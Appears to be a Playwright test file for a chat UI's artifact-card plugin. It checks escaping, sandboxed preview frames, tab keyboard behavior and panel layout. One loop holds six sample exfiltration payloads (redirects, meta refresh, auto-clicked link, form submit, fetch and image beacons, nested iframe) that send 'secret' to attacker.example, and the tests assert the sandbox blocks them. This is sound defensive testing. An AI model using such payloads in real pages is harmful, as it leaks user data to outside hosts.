/**
 * The artifact card, from a real stream — the first browser coverage the feature has.
 *
 * The artifact is `@aparte/plugin-artifacts`' now, and this runs where the examples set
 * it up (vanilla and React). The mock streams an `<artifact>` tag cut across deltas —
 * mid-attribute, mid-closing-tag — so what is exercised is the whole chain: core's
 * block-grammar parser, the plugin's segment, the card, and the gesture the preview
 * requires. Nothing here runs the model's markup before a person presses Preview.
 */

import { readFileSync } from 'node:fs';
import { test, expect, type Page } from '@playwright/test';
import { installLlmMock, MOCK_ARTIFACT_MARK, MOCK_ARTIFACT_TITLE } from '../helpers/mock-llm.js';
import { collectPageErrors } from '../helpers/actions.js';
import { ChatPage } from '../helpers/chat.js';

/** The card's own document builders. Loaded by the test that uses them: they read core's build, which the job that only lists the tests has not. */
const builders = () => import('../../packages/plugins/artifacts/src/preview-document');

test('an <artifact> tag in the prose renders as a card that opens on Code, with the prose around it intact', async ({ page }) => {
    const errors = collectPageErrors(page);
    await installLlmMock(page, { scenario: 'artifact' });
    const chat = new ChatPage(page);
    await page.goto('/');

    await chat.sendAndSettle('write me a page', { expect: 'Tell me what to change' });

    const card = chat.segment('artifact-card').first();
    await expect(card, 'the tag became a card').toBeAttached();
    await expect(card.locator('.aparte-art-card__title')).toHaveText(MOCK_ARTIFACT_TITLE);
    await expect(card).toHaveAttribute('data-artifact-type', 'html');
    // Settled: no pulse, the Preview tab offered, Download enabled.
    await expect(card).toHaveAttribute('data-streaming', 'false');
    await expect(card.locator('.aparte-art-card__pulse')).toHaveCount(0);
    await expect(card.locator('[data-tab-target="preview"]')).toBeEnabled();
    await expect(card.locator('[data-action="download"]')).toBeEnabled();

    // Opens on Code, and the code pane shows the SOURCE, escaped — not a rendered <h1>.
    await expect(card).toHaveAttribute('data-tab', 'code');
    const codePane = card.locator('.aparte-art-card__pane[data-pane="code"]');
    await expect(codePane).toContainText(`<h1>${MOCK_ARTIFACT_MARK}</h1>`);
    expect(await card.locator('h1').count(), 'the markup is shown, not rendered').toBe(0);
    await expect(card.locator('iframe'), 'no frame before a gesture').toHaveCount(0);

    // The prose on either side of the tag is still prose, in order.
    const reply = chat.lastReply;
    await expect(reply).toContainText('Here is a first draft:');
    await expect(reply).toContainText('Tell me what to change.');
    const text = await reply.innerText();
    expect(text.indexOf('Here is a first draft:')).toBeLessThan(text.indexOf(MOCK_ARTIFACT_MARK));
    expect(text.indexOf(MOCK_ARTIFACT_MARK)).toBeLessThan(text.indexOf('Tell me what to change.'));
    // And the tag itself never leaked into the text.
    expect(text).not.toContain('<artifact');
    expect(text).not.toContain('</artifact>');

    expect(errors, `uncaught page errors:\n${errors.join('\n')}`).toEqual([]);
});

test('pressing Preview mounts the sandboxed frame, once, with the policy declared twice', async ({ page }) => {
    const errors = collectPageErrors(page);
    await installLlmMock(page, { scenario: 'artifact' });
    const chat = new ChatPage(page);
    await page.goto('/');
    await chat.sendAndSettle('write me a page', { expect: 'Tell me what to change' });

    const card = chat.segment('artifact-card').first();
    const previewTab = card.locator('[data-tab-target="preview"]');
    await previewTab.click();

    await expect(card).toHaveAttribute('data-tab', 'preview');
    const frame = card.locator('iframe');
    await expect(frame).toHaveCount(1);
    // `allow-scripts` and nothing else: an opaque origin that cannot read this page.
    await expect(frame).toHaveAttribute('sandbox', 'allow-scripts');
    await expect(frame).toHaveAttribute('csp', /default-src 'none'/);
    const srcdoc = (await frame.getAttribute('srcdoc')) ?? '';
    expect(srcdoc, 'the meta policy is the half Firefox and Safari read').toContain('Content-Security-Policy');
    expect(srcdoc).toContain(MOCK_ARTIFACT_MARK);

    // The frame really rendered the document, inside the sandbox.
    const inner = page.frameLocator('.aparte-art-card__frame').frameLocator('iframe').locator('h1');
    await expect(inner).toHaveText(MOCK_ARTIFACT_MARK);

    // Back and forth does not mount a second frame — and does not destroy the first.
    await card.locator('[data-tab-target="code"]').click();
    await expect(card).toHaveAttribute('data-tab', 'code');
    await previewTab.click();
    await expect(card.locator('iframe')).toHaveCount(1);

    expect(errors, `uncaught page errors:\n${errors.join('\n')}`).toEqual([]);
});

test('a preview the person opened stays open after the next message', async ({ page }) => {
    // The next turn saves the conversation, and React redraws the earlier message's segments:
    // the new card opened on Code, the preview gone (and, timed just after the first reply's
    // save, the test above failed). The card now opens again on what the person chose.
    await installLlmMock(page, { scenario: 'artifact' });
    const chat = new ChatPage(page);
    await page.goto('/');
    await chat.sendAndSettle('write me a page', { expect: 'Tell me what to change' });
    await chat.segment('artifact-card').first().locator('[data-tab-target="preview"]').click();
    await expect(page.frameLocator('.aparte-art-card__frame').first().frameLocator('iframe').locator('h1')).toHaveText(MOCK_ARTIFACT_MARK);

    await chat.sendAndSettle('make it blue', { expect: 'Tell me what to change' });

    const first = chat.segment('artifact-card').first();
    await expect(first).toHaveAttribute('data-tab', 'preview');
    await expect(first.locator('iframe')).toHaveCount(1);
});

test('the tablist is one tab stop and the arrow keys move between Code and Preview', async ({ page }) => {
    await installLlmMock(page, { scenario: 'artifact' });
    const chat = new ChatPage(page);
    await page.goto('/');
    await chat.sendAndSettle('write me a page', { expect: 'Tell me what to change' });

    const card = chat.segment('artifact-card').first();
    const code = card.locator('[data-tab-target="code"]');
    const preview = card.locator('[data-tab-target="preview"]');
    await code.focus();
    await expect(code).toBeFocused();
    await page.keyboard.press('ArrowRight');
    await expect(preview).toBeFocused();
    await expect(preview).toHaveAttribute('aria-selected', 'true');
    await expect(code).toHaveAttribute('tabindex', '-1');
    await page.keyboard.press('Home');
    await expect(code).toBeFocused();
    await expect(code).toHaveAttribute('aria-selected', 'true');
});

test('the card\'s tabs are the kit\'s: End and ArrowLeft wrap round, and the pane not shown is hidden', async ({ page }) => {
    await installLlmMock(page, { scenario: 'artifact' });
    const chat = new ChatPage(page);
    await page.goto('/');
    await chat.sendAndSettle('write me a page', { expect: 'Tell me what to change' });

    const card = chat.segment('artifact-card').first();
    const code = card.locator('[data-tab-target="code"]');
    const preview = card.locator('[data-tab-target="preview"]');
    const codePane = card.locator('[data-pane="code"]');
    const previewPane = card.locator('[data-pane="preview"]');
    await expect(previewPane, 'Code opens; the preview pane waits, hidden').toHaveAttribute('hidden', '');

    await code.focus();
    await page.keyboard.press('End');
    await expect(preview).toBeFocused();
    await expect(card).toHaveAttribute('data-tab', 'preview');
    await expect(codePane).toHaveAttribute('hidden', '');
    await expect(previewPane).not.toHaveAttribute('hidden', /.*/);
    await expect(previewPane.locator('iframe'), 'the frame is built on the press, as before').toHaveCount(1);

    await page.keyboard.press('ArrowRight');
    await expect(code, 'past the last tab, the first').toBeFocused();
    await page.keyboard.press('ArrowLeft');
    await expect(preview, 'before the first, the last').toBeFocused();
    await expect(code).toHaveAttribute('tabindex', '-1');
    await expect(preview).toHaveAttribute('tabindex', '0');
});

/**
 * A document may run its own scripts, and must send nothing: an address it goes to can say all that the model
 * was told. No policy of its own stops a frame from going somewhere, the one of the document around it does.
 */
for (const [how, markup] of [
    ['an address it sets', "<script>location.href = 'https://attacker.example/location?d=secret'</script>"],
    ['a refresh', '<meta http-equiv="refresh" content="0;url=https://attacker.example/refresh?d=secret">'],
    ['a link it presses', '<a id="a" href="https://attacker.example/link?d=secret">x</a><script>a.click()</script>'],
    ['a form', '<form id="f" action="https://attacker.example/form"><input name="d" value="secret"></form><script>f.submit()</script>'],
    ['a request', "<script>fetch('https://attacker.example/fetch?d=secret').catch(() => {}); new Image().src = 'https://attacker.example/image?d=secret'</script>"],
    ['a frame of its own', '<iframe src="https://attacker.example/frame?d=secret"></iframe>'],
] as const) {
    test(`a previewed document runs, and cannot leave by ${how}`, async ({ page }) => {
        const left: string[] = [];
        await page.route(/attacker\.example/, (route) => { left.push(route.request().url()); return route.fulfill({ contentType: 'text/html', body: 'gone' }); });
        const { buildSafePreviewDocument, heldInPlace } = await builders();
        const srcdoc = heldInPlace(buildSafePreviewDocument('html', `<h1>A document</h1><script>console.log('it ran')</script>${markup}`, 'Page'), 'Page');
        await page.route('https://app.example/', (route) => route.fulfill({ contentType: 'text/html', body: `<!doctype html><title>App</title><iframe class="held" sandbox="allow-scripts" srcdoc="${srcdoc.replace(/&/g, '&amp;').replace(/"/g, '&quot;')}"></iframe>` }));
        // Said, not read on its page: Chromium leaves an empty frame where a document tried to go.
        const ran = page.waitForEvent('console', (said) => said.text() === 'it ran');
        await page.goto('https://app.example/');
        await ran;
        await page.waitForTimeout(600);
        expect(left).toEqual([]);
        for (const frame of page.frames()) expect(await frame.content().catch(() => ''), 'nor is it replaced').not.toContain('gone');
    });
}

/** `srcdoc` as the card mounts it, in a page of an app; what the page hears from the card's own frame is in `heard`. */
async function previewIn(page: Page, srcdoc: string): Promise<void> {
    await page.route('https://app.example/', (route) => route.fulfill({ contentType: 'text/html', body: `<!doctype html><title>App</title><script>
        heard = []; addEventListener('message', (e) => { heard.push([e.source === card.contentWindow, e.data]); e.source.postMessage('noted', '*'); });
        </script><iframe id="card" sandbox="allow-scripts" height="200" srcdoc="${srcdoc.replace(/&/g, '&amp;').replace(/"/g, '&quot;')}"></iframe>` }));
    await page.goto('https://app.example/');
}

test('a document an app built still talks with its page, one frame further', async ({ page }) => {
    const { heldInPlace } = await builders();
    await previewIn(page, heldInPlace("<p id=p>x</p><script>addEventListener('message', (e) => { p.textContent = e.data; }); parent.postMessage({ height: 123 }, '*')</script>", 'Page'));
    await expect(page.frameLocator('#card').frameLocator('iframe').locator('p')).toHaveText('noted');
    expect(await page.evaluate('heard')).toEqual([[true, { height: 123 }]]);
});

test('a link to a heading of the document goes to it', async ({ page }) => {
    const { buildSafePreviewDocument, heldInPlace } = await builders();
    await previewIn(page, heldInPlace(buildSafePreviewDocument('html', '<a href="#end">To the end</a><div style="height:2000px"></div><h2 id="end">The end</h2>', 'Page'), 'Page'));
    const doc = page.frameLocator('#card').frameLocator('iframe');
    await doc.getByRole('link').click();
    await expect(doc.getByRole('heading', { name: 'The end' })).toBeInViewport();
});

/** A Markdown document may carry the classes of the app's own library, `position-fixed` among them: in the panel as in a message, nothing in it lies over the page. */
test('a document opened in the panel covers nothing of the page, whatever its classes', async ({ page }) => {
    const css = readFileSync(new URL('../../packages/plugins/artifacts/src/panel/panel.css', import.meta.url), 'utf8');
    await page.setContent(`<style>${css}
        body { margin: 0 } main { height: 100px } .panel { height: 300px; margin-left: 400px }
        .position-fixed { position: fixed; inset: 0; background: white }</style>
        <main id="page">The app</main>
        <div class="panel"><div class="aparte-art-card__prose"><div class="aparte-segment-content"><p>A document</p><div class="position-fixed" id="cover">Sign in again</div></div></div></div>`);
    const on = (x: number, y: number) => page.evaluate(([px, py]) => document.elementFromPoint(px!, py!)?.id, [x, y]);
    expect(await on(20, 20), 'the app is still under the pointer').toBe('page');
    expect(await on(500, 200), 'and the document stays in its panel').toBe('cover');
});
